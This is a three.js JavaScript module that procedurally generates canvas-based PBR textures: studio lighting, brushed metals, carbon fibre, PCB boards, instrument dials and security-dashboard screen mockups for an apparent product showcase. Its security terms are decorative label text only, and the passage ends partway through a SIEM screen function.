/**
 * Procedural PBR Texture Forge & Neutral Photographic Studio IBL
 * Pure architectural dark obsidian, brushed steel, brass, copper, woven carbon,
 * FR-4 copper PCB, and realistic enterprise SIEM / OLED hardware displays.
 * Zero "AI blue" neon tints.
 */
import * as THREE from '../vendor/three.module.min.js';

const cache = new Map();

function makeCanvas(w, h) {
  const c = document.createElement('canvas');
  c.width = w;
  c.height = h;
  return [c, c.getContext('2d')];
}

const IS_MOBILE_GPU = typeof window !== 'undefined' && (window.innerWidth <= 820 || (navigator.maxTouchPoints || 0) > 0);

function toTexture(canvas, { repeat = [1, 1], srgb = true, anisotropy = 8 } = {}) {
  const tex = new THREE.CanvasTexture(canvas);
  tex.wrapS = THREE.RepeatWrapping;
  tex.wrapT = THREE.RepeatWrapping;
  tex.repeat.set(repeat[0], repeat[1]);
  tex.anisotropy = IS_MOBILE_GPU ? Math.min(anisotropy, 4) : anisotropy;
  if (srgb) tex.colorSpace = THREE.SRGBColorSpace;
  tex.needsUpdate = true;
  return tex;
}

function mulberry32(seed) {
  let a = seed >>> 0;
  return () => {
    a |= 0;
    a = (a + 0x6D2B79F5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

/**
 * Apple-Grade Bright White Cyclorama Studio Softbox IBL Environment
 * High-contrast neutral daylight softboxes + subtle architectural dark flags
 * so brushed titanium, matte black anodized aluminum, copper, brass, and glass
 * achieve realistic Apple product photography specular highlights on white.
 */
export function createStudioEnvironment(renderer) {
  if (cache.has('studioEnv')) return cache.get('studioEnv');

  const pmrem = new THREE.PMREMGenerator(renderer);
  pmrem.compileEquirectangularShader();

  const envScene = new THREE.Scene();
  envScene.background = new THREE.Color(0xececef);

  const addPanel = (color, intensity, w, h, pos, lookAt = [0, 0, 0]) => {
    const mat = new THREE.MeshBasicMaterial({
      color: new THREE.Color(color).multiplyScalar(intensity),
      side: THREE.DoubleSide,
    });
    const mesh = new THREE.Mesh(new THREE.PlaneGeometry(w, h), mat);
    mesh.position.set(...pos);
    mesh.lookAt(...lookAt);
    envScene.add(mesh);
  };

  // Bright neutral daylight overhead cyclorama
  addPanel(0xffffff, 2.2, 18, 10, [0, 12, 2]);
  // Right warm architectural softbox
  addPanel(0xfff7ea, 1.85, 10, 12, [13, 5, 9]);
  // Left neutral cool-white fill wall
  addPanel(0xf4f4f6, 1.65, 14, 10, [-14, 4, 6]);
  // Crisp rear rim strip
  addPanel(0xffffff, 2.4, 18, 3.2, [0, 7.5, -14]);
  // Dark photographic negative-fill flags (gives metallic bevels crisp dark studio contrast!)
  addPanel(0x161618, 1.0, 6, 12, [-10, 2, -10]);
  addPanel(0x1c1c1f, 1.0, 6, 10, [11, 1, -8]);
  // Bright matte white studio floor bounce
  addPanel(0xe6e6ea, 1.05, 28, 28, [0, -10, 0]);

  const rt = pmrem.fromScene(envScene, 0.035);
  pmrem.dispose();
  envScene.traverse((o) => {
    if (o.geometry) o.geometry.dispose();
    if (o.material) o.material.dispose();
  });

  cache.set('studioEnv', rt.texture);
  return rt.texture;
}

/**
 * Soft Photographic Contact Shadow Radial Gradient (grounds hardware on white studio floor)
 */
export function getContactShadowTexture() {
  if (cache.has('contactShadow')) return cache.get('contactShadow');
  const size = 256;
  const [canvas, ctx] = makeCanvas(size, size);
  const g = ctx.createRadialGradient(128, 128, 14, 128, 128, 124);
  g.addColorStop(0, 'rgba(18, 18, 22, 0.24)');
  g.addColorStop(0.5, 'rgba(18, 18, 22, 0.11)');
  g.addColorStop(0.82, 'rgba(18, 18, 22, 0.03)');
  g.addColorStop(1, 'rgba(18, 18, 22, 0.0)');
  ctx.fillStyle = g;
  ctx.fillRect(0, 0, size, size);
  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set('contactShadow', tex);
  return tex;
}

/**
 * Brushed Anodized Metal (Obsidian / Gunmetal / Raw Steel / Brass / Copper)
 */
export function getBrushedMetalTextures(variant = 'dark', repeat = [2, 2]) {
  const key = `brushed:${variant}:${repeat.join(',')}`;
  if (cache.has(key)) return cache.get(key);

  const size = 512;
  const rand = mulberry32(variant === 'gold' ? 911 : variant === 'silver' ? 404 : 107);
  const [cCol, ctxC] = makeCanvas(size, size);
  const [cBump, ctxB] = makeCanvas(size, size);
  const [cRough, ctxR] = makeCanvas(size, size);

  const palettes = {
    dark: { base: '#1a1b1e', streakA: 'rgba(255,252,245,0.06)', streakB: 'rgba(0,0,0,0.18)', roughBase: '#5e5e5e' },
    titanium: { base: '#383a3f', streakA: 'rgba(248,245,238,0.09)', streakB: 'rgba(10,10,12,0.15)', roughBase: '#4c4c4c' },
    silver: { base: '#96989d', streakA: 'rgba(255,255,255,0.14)', streakB: 'rgba(22,22,25,0.12)', roughBase: '#3c3c3c' },
    gold: { base: '#b8944f', streakA: 'rgba(255,246,216,0.14)', streakB: 'rgba(62,42,12,0.15)', roughBase: '#424242' },
    copper: { base: '#b26b47', streakA: 'rgba(255,222,195,0.14)', streakB: 'rgba(56,24,10,0.16)', roughBase: '#464646' },
    walnut: { base: '#211b17', streakA: 'rgba(110,82,58,0.16)', streakB: 'rgba(8,6,5,0.28)', roughBase: '#8e8e8e' },
  };
  const pal = palettes[variant] || palettes.dark;

  ctxC.fillStyle = pal.base;
  ctxC.fillRect(0, 0, size, size);
  ctxB.fillStyle = '#808080';
  ctxB.fillRect(0, 0, size, size);
  ctxR.fillStyle = pal.roughBase;
  ctxR.fillRect(0, 0, size, size);

  for (let i = 0; i < 60; i++) {
    const y = rand() * size;
    const h = 1 + rand() * 8;
    ctxC.fillStyle = rand() > 0.5 ? 'rgba(255,255,255,0.02)' : 'rgba(0,0,0,0.04)';
    ctxC.fillRect(0, y, size, h);
  }

  for (let i = 0; i < 2400; i++) {
    const y = rand() * size;
    const x = rand() * size;
    const len = 40 + rand() * 240;
    const light = rand() > 0.48;
    ctxC.fillStyle = light ? pal.streakA : pal.streakB;
    ctxC.fillRect(x, y, len, 1);
    if (x + len > size) ctxC.fillRect(0, y, x + len - size, 1);

    const bVal = light ? Math.floor(140 + rand() * 48) : Math.floor(75 + rand() * 45);
    ctxB.fillStyle = `rgb(${bVal},${bVal},${bVal})`;
    ctxB.fillRect(x, y, len, 1);

    const rVal = light ? Math.floor(55 + rand() * 35) : Math.floor(95 + rand() * 45);
    ctxR.fillStyle = `rgb(${rVal},${rVal},${rVal})`;
    ctxR.fillRect(x, y, len, 1);
  }

  ctxB.strokeStyle = 'rgba(20,20,20,0.48)';
  ctxB.lineWidth = 2;
  ctxB.strokeRect(1, 1, size - 2, size - 2);

  const bundle = {
    map: toTexture(cCol, { repeat, srgb: true }),
    bumpMap: toTexture(cBump, { repeat, srgb: false }),
    roughnessMap: toTexture(cRough, { repeat, srgb: false }),
  };
  cache.set(key, bundle);
  return bundle;
}

/**
 * Precision Anodized Optical Breadboard (Thorlabs / Zeiss M6 Tapped Hole Grid)
 */
export function getOpticalBreadboardTextures(repeat = [4, 4]) {
  const key = `breadboard:${repeat.join(',')}`;
  if (cache.has(key)) return cache.get(key);

  const size = 256;
  const [cCol, ctxC] = makeCanvas(size, size);
  const [cBump, ctxB] = makeCanvas(size, size);
  const [cRough, ctxR] = makeCanvas(size, size);

  ctxC.fillStyle = '#141518';
  ctxC.fillRect(0, 0, size, size);
  ctxB.fillStyle = '#a0a0a0';
  ctxB.fillRect(0, 0, size, size);
  ctxR.fillStyle = '#7c7c7c';
  ctxR.fillRect(0, 0, size, size);

  // Hairline engraved machining grid
  ctxC.strokeStyle = 'rgba(255,250,240,0.035)';
  ctxC.lineWidth = 1;
  const step = 32;
  for (let i = 0; i <= size; i += step) {
    ctxC.beginPath();
    ctxC.moveTo(i, 0);
    ctxC.lineTo(i, size);
    ctxC.stroke();
    ctxC.beginPath();
    ctxC.moveTo(0, i);
    ctxC.lineTo(size, i);
    ctxC.stroke();
  }

  // Countersunk M6 tapped mounting holes
  for (let y = step / 2; y < size; y += step) {
    for (let x = step / 2; x < size; x += step) {
      ctxC.beginPath();
      ctxC.arc(x, y, 5.2, 0, Math.PI * 2);
      ctxC.fillStyle = '#25272c';
      ctxC.fill();
      ctxC.beginPath();
      ctxC.arc(x, y, 3.2, 0, Math.PI * 2);
      ctxC.fillStyle = '#060607';
      ctxC.fill();

      ctxB.beginPath();
      ctxB.arc(x, y, 4.5, 0, Math.PI * 2);
      ctxB.fillStyle = '#181818';
      ctxB.fill();

      ctxR.beginPath();
      ctxR.arc(x, y, 5.2, 0, Math.PI * 2);
      ctxR.fillStyle = '#383838';
      ctxR.fill();
    }
  }

  const bundle = {
    map: toTexture(cCol, { repeat, srgb: true }),
    bumpMap: toTexture(cBump, { repeat, srgb: false }),
    roughnessMap: toTexture(cRough, { repeat, srgb: false }),
  };
  cache.set(key, bundle);
  return bundle;
}

/**
 * 2x2 Twill Woven Carbon Fiber (First-Responder UAV Airframe)
 */
export function getCarbonFiberTextures(repeat = [6, 6]) {
  const key = `carbon:${repeat.join(',')}`;
  if (cache.has(key)) return cache.get(key);

  const size = 256;
  const cell = 16;
  const [cCol, ctxC] = makeCanvas(size, size);
  const [cBump, ctxB] = makeCanvas(size, size);
  const [cRough, ctxR] = makeCanvas(size, size);

  ctxC.fillStyle = '#0e0f11';
  ctxC.fillRect(0, 0, size, size);
  ctxB.fillStyle = '#404040';
  ctxB.fillRect(0, 0, size, size);
  ctxR.fillStyle = '#606060';
  ctxR.fillRect(0, 0, size, size);

  for (let row = 0; row < size / cell; row++) {
    for (let col = 0; col < size / cell; col++) {
      const phase = (row + col) % 4;
      const horizontal = phase < 2;
      const x = col * cell;
      const y = row * cell;

      const gradC = horizontal
        ? ctxC.createLinearGradient(x, y, x + cell, y)
        : ctxC.createLinearGradient(x, y, x, y + cell);
      gradC.addColorStop(0, '#111214');
      gradC.addColorStop(0.5, horizontal ? '#2d2f33' : '#212226');
      gradC.addColorStop(1, '#0f1012');
      ctxC.fillStyle = gradC;
      ctxC.fillRect(x + 0.5, y + 0.5, cell - 1, cell - 1);

      ctxC.fillStyle = 'rgba(255,255,255,0.04)';
      for (let f = 2; f < cell - 1; f += 3) {
        if (horizontal) ctxC.fillRect(x + 1, y + f, cell - 2, 1);
        else ctxC.fillRect(x + f, y + 1, 1, cell - 2);
      }

      const gradB = horizontal
        ? ctxB.createLinearGradient(x, y, x + cell, y)
        : ctxB.createLinearGradient(x, y, x, y + cell);
      gradB.addColorStop(0, '#555');
      gradB.addColorStop(0.5, '#dcdcdc');
      gradB.addColorStop(1, '#555');
      ctxB.fillStyle = gradB;
      ctxB.fillRect(x + 1, y + 1, cell - 2, cell - 2);

      ctxR.fillStyle = horizontal ? '#464646' : '#787878';
      ctxR.fillRect(x + 1, y + 1, cell - 2, cell - 2);
    }
  }

  const bundle = {
    map: toTexture(cCol, { repeat, srgb: true }),
    bumpMap: toTexture(cBump, { repeat, srgb: false }),
    roughnessMap: toTexture(cRough, { repeat, srgb: false }),
  };
  cache.set(key, bundle);
  return bundle;
}

/**
 * Precision CNC Perforated Server Vent Grille
 */
export function getVentGrilleTextures(repeat = [3, 1]) {
  const key = `vent:${repeat.join(',')}`;
  if (cache.has(key)) return cache.get(key);

  const size = 256;
  const [cCol, ctxC] = makeCanvas(size, size);
  const [cBump, ctxB] = makeCanvas(size, size);

  ctxC.fillStyle = '#1c1d21';
  ctxC.fillRect(0, 0, size, size);
  ctxB.fillStyle = '#c8c8c8';
  ctxB.fillRect(0, 0, size, size);

  const r = 7;
  const dx = 18;
  const dy = 15.5;
  for (let row = 0; row < 18; row++) {
    for (let col = 0; col < 16; col++) {
      const cx = col * dx + (row % 2 ? dx * 0.5 : 0);
      const cy = row * dy;
      ctxC.beginPath();
      ctxC.arc(cx, cy, r, 0, Math.PI * 2);
      ctxC.fillStyle = '#050506';
      ctxC.fill();
      ctxC.strokeStyle = 'rgba(255,252,245,0.08)';
      ctxC.lineWidth = 1;
      ctxC.stroke();

      ctxB.beginPath();
      ctxB.arc(cx, cy, r, 0, Math.PI * 2);
      ctxB.fillStyle = '#151515';
      ctxB.fill();
    }
  }

  const bundle = {
    map: toTexture(cCol, { repeat, srgb: true }),
    bumpMap: toTexture(cBump, { repeat, srgb: false }),
  };
  cache.set(key, bundle);
  return bundle;
}

/**
 * High-Detail 1024px FR-4 Embedded PCB Texture Set (Color + Bump + Roughness + Emissive)
 */
export function getPCBTextures(variant = 'iot') {
  const key = `pcb:${variant}`;
  if (cache.has(key)) return cache.get(key);

  const size = 1024;
  const rand = mulberry32(variant === 'iot' ? 2023 : 2026);
  const [cCol, ctxC] = makeCanvas(size, size);
  const [cBump, ctxB] = makeCanvas(size, size);
  const [cRough, ctxR] = makeCanvas(size, size);
  const [cEmis, ctxE] = makeCanvas(size, size);

  // Authentic matte FR-4 dark forest-green (IoT) or matte charcoal-black (Server/B300)
  ctxC.fillStyle = variant === 'iot' ? '#0b241c' : '#121315';
  ctxC.fillRect(0, 0, size, size);
  ctxB.fillStyle = '#505050';
  ctxB.fillRect(0, 0, size, size);
  ctxR.fillStyle = '#a8a8a8';
  ctxR.fillRect(0, 0, size, size);
  ctxE.fillStyle = '#000000';
  ctxE.fillRect(0, 0, size, size);

  ctxC.fillStyle = 'rgba(255,255,255,0.015)';
  for (let i = 0; i < size; i += 8) {
    ctxC.fillRect(0, i, size, 1);
    ctxC.fillRect(i, 0, 1, size);
  }

  const drawPour = (x, y, w, h) => {
    ctxC.fillStyle = variant === 'iot' ? '#103529' : '#1a1b1f';
    ctxC.fillRect(x, y, w, h);
    ctxB.fillStyle = '#6c6c6c';
    ctxB.fillRect(x, y, w, h);
  };
  drawPour(48, 48, 400, 360);
  drawPour(540, 60, 420, 380);
  drawPour(60, 520, 440, 430);
  drawPour(560, 540, 400, 410);

  const traceColor = variant === 'iot' ? '#1f6a52' : '#3a362e';
  const drawTrace = (pts, width = 4, glow = false) => {
    const strokeOn = (ctx, color, w) => {
      ctx.beginPath();
      ctx.moveTo(pts[0][0], pts[0][1]);
      for (let i = 1; i < pts.length; i++) ctx.lineTo(pts[i][0], pts[i][1]);
      ctx.strokeStyle = color;
      ctx.lineWidth = w;
      ctx.lineCap = 'round';
      ctx.lineJoin = 'round';
      ctx.stroke();
    };
    strokeOn(ctxC, glow ? '#c89b44' : traceColor, width);
    strokeOn(ctxB, '#bcbcbc', width);
    strokeOn(ctxR, glow ? '#282828' : '#707070', width);
    if (glow) strokeOn(ctxE, '#e64d3d', width + 1);
  };

  for (let b = -6; b <= 6; b++) {
    const off = b * 14;
    drawTrace([[420, 512 + off], [310, 512 + off], [250, 452 + off], [150, 452 + off]], 3.5, variant === 'iot' && (b === -1 || b === 0));
    drawTrace([[604, 512 + off], [710, 512 + off], [765, 567 + off], [885, 567 + off]], 3.5, variant === 'iot' && (b === 1 || b === 2));
    drawTrace([[512 + off, 420], [512 + off, 310], [462 + off, 260], [462 + off, 165]], 3.5, variant === 'iot' && b === 0);
    drawTrace([[512 + off, 604], [512 + off, 740], [560 + off, 788], [560 + off, 910]], 3.5, false);
  }

  for (let i = 0; i < 65; i++) {
    const sx = 80 + rand() * 860;
    const sy = 80 + rand() * 860;
    const dir = Math.floor(rand() * 4);
    const len1 = 30 + rand() * 90;
    const len2 = 25 + rand() * 70;
    const p2 = dir === 0 ? [sx + len1, sy] : dir === 1 ? [sx - len1, sy] : dir === 2 ? [sx, sy + len1] : [sx, sy - len1];
    const p3 = [p2[0] + (rand() > 0.5 ? len2 : -len2), p2[1] + (rand() > 0.5 ? len2 : -len2)];
    drawTrace([[sx, sy], p2, p3], 2.5, false);
  }

  const drawVia = (x, y, rOuter = 7, rInner = 3) => {
    ctxC.beginPath();
    ctxC.arc(x, y, rOuter, 0, Math.PI * 2);
    ctxC.fillStyle = '#caa252';
    ctxC.fill();
    ctxC.beginPath();
    ctxC.arc(x, y, rInner, 0, Math.PI * 2);
    ctxC.fillStyle = '#060607';
    ctxC.fill();

    ctxB.beginPath();
    ctxB.arc(x, y, rOuter, 0, Math.PI * 2);
    ctxB.fillStyle = '#f0f0f0';
    ctxB.fill();
    ctxB.beginPath();
    ctxB.arc(x, y, rInner, 0, Math.PI * 2);
    ctxB.fillStyle = '#101010';
    ctxB.fill();

    ctxR.beginPath();
    ctxR.arc(x, y, rOuter, 0, Math.PI * 2);
    ctxR.fillStyle = '#202020';
    ctxR.fill();
  };

  for (let i = 0; i < 140; i++) drawVia(64 + rand() * 896, 64 + rand() * 896, 5 + rand() * 3, 2);
  [[58, 58], [966, 58], [58, 966], [966, 966]].forEach(([mx, my]) => drawVia(mx, my, 26, 13));

  ctxC.fillStyle = '#caa252';
  ctxR.fillStyle = '#222222';
  ctxB.fillStyle = '#eaeaea';
  for (let p = 0; p < 16; p++) {
    const o = 418 + p * 12;
    [[o, 396, 7, 18], [o, 610, 7, 18], [396, o, 18, 7], [610, o, 18, 7]].forEach(([rx, ry, rw, rh]) => {
      ctxC.fillRect(rx, ry, rw, rh);
      ctxR.fillRect(rx, ry, rw, rh);
      ctxB.fillRect(rx, ry, rw, rh);
    });
  }

  ctxC.strokeStyle = 'rgba(235, 232, 224, 0.52)';
  ctxC.fillStyle = 'rgba(235, 232, 224, 0.72)';
  ctxC.lineWidth = 2;
  ctxC.strokeRect(24, 24, size - 48, size - 48);
  ctxC.strokeRect(384, 384, 256, 256);
  ctxC.font = '600 18px "IBM Plex Mono", monospace';
  ctxC.fillText(variant === 'iot' ? 'REV 2.4 // IOT-GW-SOC' : 'NAUSS-2U // WIREOWNED BACKPLANE', 96, 72);
  ctxC.fillText(variant === 'iot' ? 'U1: ARM-SOC' : 'ENC-BUS: WIRE MECHANICS', 392, 372);
  ctxC.fillText(variant === 'iot' ? 'U2: SPI-FLASH 128M' : 'NVME: AUDITED STORE', 370, 152);
  ctxC.fillText(variant === 'iot' ? 'J1: UART0 [TX/RX/GND]' : 'WORM: OFF-HOST CUSTODY', 660, 880);
  ctxC.fillText(variant === 'iot' ? 'RF-MOD // 2.4GHz' : '8-PORT SFP+ TAP', 95, 420);
  ctxC.fillText(variant === 'iot' ? 'CWE-306 / 639 / 862' : '96.3% NON-LLM PATH', 690, 72);

  const bundle = {
    map: toTexture(cCol, { repeat: [1, 1], srgb: true }),
    bumpMap: toTexture(cBump, { repeat: [1, 1], srgb: false }),
    roughnessMap: toTexture(cRough, { repeat: [1, 1], srgb: false }),
    emissiveMap: toTexture(cEmis, { repeat: [1, 1], srgb: true }),
  };
  cache.set(key, bundle);
  return bundle;
}

/**
 * Laser-Etched Precision Instrument Dial (Warm Brass & Charcoal, Zero Blue)
 */
export function getInstrumentDialTexture(labels = ['EXPLOIT', 'PoC', 'CISA KEV', 'DISCLOSE', 'PATCH', '49K CVES', '164K SIG', '7-30D LEAD'], accent = '#c8a258') {
  const key = `dial:${labels.join('|')}:${accent}`;
  if (cache.has(key)) return cache.get(key);

  const size = 1024;
  const cx = size / 2;
  const cy = size / 2;
  const [canvas, ctx] = makeCanvas(size, size);

  ctx.clearRect(0, 0, size, size);

  const bg = ctx.createRadialGradient(cx, cy, 40, cx, cy, 500);
  bg.addColorStop(0, 'rgba(22, 22, 24, 0.96)');
  bg.addColorStop(0.78, 'rgba(13, 13, 15, 0.98)');
  bg.addColorStop(1, 'rgba(8, 8, 9, 0.0)');
  ctx.fillStyle = bg;
  ctx.beginPath();
  ctx.arc(cx, cy, 498, 0, Math.PI * 2);
  ctx.fill();

  [140, 240, 340, 425, 468, 492].forEach((r, idx) => {
    ctx.beginPath();
    ctx.arc(cx, cy, r, 0, Math.PI * 2);
    ctx.strokeStyle = idx === 4 ? `${accent}99` : 'rgba(238, 232, 220, 0.14)';
    ctx.lineWidth = idx === 4 ? 2.2 : 1.2;
    ctx.stroke();
  });

  for (let i = 0; i < 180; i++) {
    const ang = (i / 180) * Math.PI * 2;
    const major = i % 15 === 0;
    const mid = i % 5 === 0;
    const r0 = major ? 434 : mid ? 446 : 455;
    const r1 = 468;
    ctx.beginPath();
    ctx.moveTo(cx + Math.cos(ang) * r0, cy + Math.sin(ang) * r0);
    ctx.lineTo(cx + Math.cos(ang) * r1, cy + Math.sin(ang) * r1);
    ctx.strokeStyle = major ? accent : mid ? 'rgba(240,235,224,0.42)' : 'rgba(240,235,224,0.16)';
    ctx.lineWidth = major ? 2.5 : 1.2;
    ctx.stroke();
  }

  ctx.font = '600 22px "IBM Plex Mono", monospace';
  ctx.textAlign = 'center';
  ctx.textBaseline = 'middle';
  labels.forEach((lbl, idx) => {
    const ang = (idx / labels.length) * Math.PI * 2 - Math.PI / 2;
    const r = 390;
    ctx.save();
    ctx.translate(cx + Math.cos(ang) * r, cy + Math.sin(ang) * r);
    ctx.rotate(ang + Math.PI / 2);
    ctx.fillStyle = idx % 2 === 0 ? accent : 'rgba(238, 232, 220, 0.78)';
    ctx.fillText(lbl, 0, 0);
    ctx.restore();
  });

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}


/**
 * Silicon Die Photolithography Texture (Dark Obsidian + Warm Brass/Gold, Zero Blue)
 */
export function getSiliconDieTexture(label = '20B', accent = '#c8a258') {
  const key = `die:${label}:${accent}`;
  if (cache.has(key)) return cache.get(key);

  const size = 512;
  const [cCol, ctxC] = makeCanvas(size, size);
  const [cEmis, ctxE] = makeCanvas(size, size);

  ctxC.fillStyle = '#111214';
  ctxC.fillRect(0, 0, size, size);
  ctxE.fillStyle = '#000000';
  ctxE.fillRect(0, 0, size, size);

  ctxC.strokeStyle = '#525459';
  ctxC.lineWidth = 14;
  ctxC.strokeRect(12, 12, size - 24, size - 24);

  const cols = 8;
  const rows = 8;
  const pad = 42;
  const cellW = (size - pad * 2) / cols;
  const cellH = (size - pad * 2) / rows;
  for (let r = 0; r < rows; r++) {
    for (let c = 0; c < cols; c++) {
      const x = pad + c * cellW + 3;
      const y = pad + r * cellH + 3;
      const w = cellW - 6;
      const h = cellH - 6;
      const isCenter = r >= 2 && r <= 5 && c >= 2 && c <= 5;
      ctxC.fillStyle = isCenter ? '#1f2023' : '#17181b';
      ctxC.fillRect(x, y, w, h);
      ctxC.strokeStyle = isCenter ? `${accent}55` : 'rgba(200, 196, 186, 0.16)';
      ctxC.lineWidth = 1.5;
      ctxC.strokeRect(x, y, w, h);
    }
  }

  ctxC.fillStyle = '#c8a258';
  for (let i = 0; i < 20; i++) {
    const p = 52 + i * 21.4;
    ctxC.fillRect(p, 20, 8, 12);
    ctxC.fillRect(p, size - 32, 8, 12);
    ctxC.fillRect(20, p, 12, 8);
    ctxC.fillRect(size - 32, p, 12, 8);
  }

  ctxC.fillStyle = 'rgba(10, 10, 12, 0.92)';
  ctxC.fillRect(136, 198, 240, 116);
  ctxC.strokeStyle = accent;
  ctxC.lineWidth = 2.5;
  ctxC.strokeRect(136, 198, 240, 116);

  ctxC.fillStyle = '#efeae0';
  ctxC.font = '700 50px "IBM Plex Mono", monospace';
  ctxC.textAlign = 'center';
  ctxC.textBaseline = 'middle';
  ctxC.fillText(label, size / 2, size / 2 - 4);

  ctxC.fillStyle = accent;
  ctxC.font = '500 14px "IBM Plex Mono", monospace';
  ctxC.fillText('DOMAIN SECURITY MODEL', size / 2, size / 2 + 36);

  ctxE.strokeStyle = accent;
  ctxE.lineWidth = 2;
  ctxE.strokeRect(136, 198, 240, 116);
  ctxE.fillStyle = accent;
  ctxE.font = '700 50px "IBM Plex Mono", monospace';
  ctxE.textAlign = 'center';
  ctxE.textBaseline = 'middle';
  ctxE.fillText(label, size / 2, size / 2 - 4);

  const bundle = {
    map: toTexture(cCol, { repeat: [1, 1], srgb: true }),
    emissiveMap: toTexture(cEmis, { repeat: [1, 1], srgb: true }),
  };
  cache.set(key, bundle);
  return bundle;
}

/**
 * Tactile Milled Copper Fin Heatsink Texture
 */
export function getCopperFinTextures(repeat = [2, 1]) {
  const key = `copperFin:${repeat.join(',')}`;
  if (cache.has(key)) return cache.get(key);

  const size = 256;
  const [cCol, ctxC] = makeCanvas(size, size);
  const [cBump, ctxB] = makeCanvas(size, size);

  for (let x = 0; x < size; x++) {
    const wave = Math.sin((x / size) * Math.PI * 32) * 0.5 + 0.5;
    const r = Math.floor(74 + wave * 134);
    const g = Math.floor(40 + wave * 74);
    const b = Math.floor(24 + wave * 46);
    ctxC.fillStyle = `rgb(${r},${g},${b})`;
    ctxC.fillRect(x, 0, 1, size);

    const bv = Math.floor(30 + wave * 215);
    ctxB.fillStyle = `rgb(${bv},${bv},${bv})`;
    ctxB.fillRect(x, 0, 1, size);
  }

  const bundle = {
    map: toTexture(cCol, { repeat, srgb: true }),
    bumpMap: toTexture(cBump, { repeat, srgb: false }),
  };
  cache.set(key, bundle);
  return bundle;
}

/**
 * Crisp Floating Architectural Label Plate Texture
 */
export function getLabelPlateTexture(text, sub = '', accent = '#c8a258') {
  const key = `lbl:${text}:${sub}:${accent}`;
  if (cache.has(key)) return cache.get(key);

  const [canvas, ctx] = makeCanvas(420, 96);
  ctx.fillStyle = 'rgba(11, 11, 13, 0.92)';
  ctx.fillRect(4, 4, 412, 88);

  ctx.strokeStyle = `${accent}aa`;
  ctx.lineWidth = 2;
  ctx.strokeRect(4, 4, 412, 88);

  ctx.fillStyle = accent;
  ctx.fillRect(4, 4, 8, 88);

  ctx.fillStyle = '#efeae0';
  ctx.font = '600 22px "IBM Plex Mono", monospace';
  ctx.textBaseline = 'middle';
  ctx.fillText(text, 26, sub ? 34 : 48);

  if (sub) {
    ctx.fillStyle = 'rgba(182, 178, 168, 0.88)';
    ctx.font = '400 16px "IBM Plex Mono", monospace';
    ctx.fillText(sub, 26, 66);
  }

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}


/**
 * Hero Appliance Monochrome Amber/Ivory OLED Oscilloscope Screen Texture
 */
export function getHeroOledTexture() {
  if (cache.has('heroOled')) return cache.get('heroOled');
  const [canvas, ctx] = makeCanvas(1024, 512);

  ctx.fillStyle = '#080809';
  ctx.fillRect(0, 0, 1024, 512);
  ctx.strokeStyle = 'rgba(200, 162, 88, 0.45)';
  ctx.lineWidth = 3;
  ctx.strokeRect(12, 12, 1000, 488);

  // Subtle oscilloscope calibration grid
  ctx.strokeStyle = 'rgba(239, 234, 224, 0.06)';
  ctx.lineWidth = 1;
  for (let x = 64; x < 1000; x += 64) {
    ctx.beginPath(); ctx.moveTo(x, 66); ctx.lineTo(x, 380); ctx.stroke();
  }
  for (let y = 96; y < 380; y += 48) {
    ctx.beginPath(); ctx.moveTo(28, y); ctx.lineTo(996, y); ctx.stroke();
  }

  // Header bar
  ctx.fillStyle = '#141416';
  ctx.fillRect(14, 14, 996, 48);
  ctx.fillStyle = '#c8a258';
  ctx.font = '600 20px "IBM Plex Mono", monospace';
  ctx.fillText('NAUSS // AIR-GAPPED SECURITY TELEMETRY BUS', 30, 45);
  ctx.fillStyle = '#339c70';
  ctx.fillText('LOCAL ENCODER: LOCKED', 735, 45);

  // Waveform 1: Amber WireOwned traffic curve
  ctx.beginPath();
  ctx.strokeStyle = '#d4a34a';
  ctx.lineWidth = 3;
  for (let x = 32; x < 988; x += 6) {
    const t = (x - 32) / 956;
    const y = 210 - Math.sin(t * 22) * 34 - Math.cos(t * 7.5) * 28 - (t > 0.62 && t < 0.72 ? 68 : 0);
    if (x === 32) ctx.moveTo(x, y); else ctx.lineTo(x, y);
  }
  ctx.stroke();

  // Waveform 2: Muted emerald local-cache baseline
  ctx.beginPath();
  ctx.strokeStyle = '#38a173';
  ctx.lineWidth = 2.2;
  for (let x = 32; x < 988; x += 6) {
    const t = (x - 32) / 956;
    const y = 315 - Math.sin(t * 14 + 1.2) * 18 - Math.cos(t * 31) * 10;
    if (x === 32) ctx.moveTo(x, y); else ctx.lineTo(x, y);
  }
  ctx.stroke();

  // Bottom structured spec telemetry row
  ctx.fillStyle = '#111214';
  ctx.fillRect(24, 396, 976, 92);
  ctx.strokeStyle = 'rgba(239, 234, 224, 0.14)';
  ctx.strokeRect(24, 396, 976, 92);

  const cols = [
    ['WIREOWNED', '5.7M REQ · 96.3% LOCAL'],
    ['DRONE VLM', '8×H200 · 60 FPS DISTILL'],
    ['AGENTIC SOC', '3B/7B/20B · 200 EPS'],
    ['VULNSOCIAL', '49K CVES · 164K SIG'],
  ];
  cols.forEach((c, idx) => {
    const x = 44 + idx * 242;
    ctx.fillStyle = '#8b877e';
    ctx.font = '500 15px "IBM Plex Mono", monospace';
    ctx.fillText(c[0], x, 428);
    ctx.fillStyle = idx === 0 ? '#d4a34a' : '#efeae0';
    ctx.font = '600 17px "IBM Plex Mono", monospace';
    ctx.fillText(c[1], x, 462);
  });

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set('heroOled', tex);
  return tex;
}

/**
 * REAL-WORLD ENTERPRISE SIEM / AGENTIC SOC MAIN CONSOLE SCREEN (1024x512)
 */
export function getSiemMainScreenTexture(guardAlert = false) {
  const key = `siemMain:${guardAlert ? 1 : 0}`;
  if (cache.has(key)) return cache.get(key);
  const [canvas, ctx] = makeCanvas(1024, 512);

  ctx.fillStyle = '#0a0a0c';
  ctx.fillRect(0, 0, 1024, 512);

  // Top SIEM Chrome Bar
  ctx.fillStyle = '#141417';
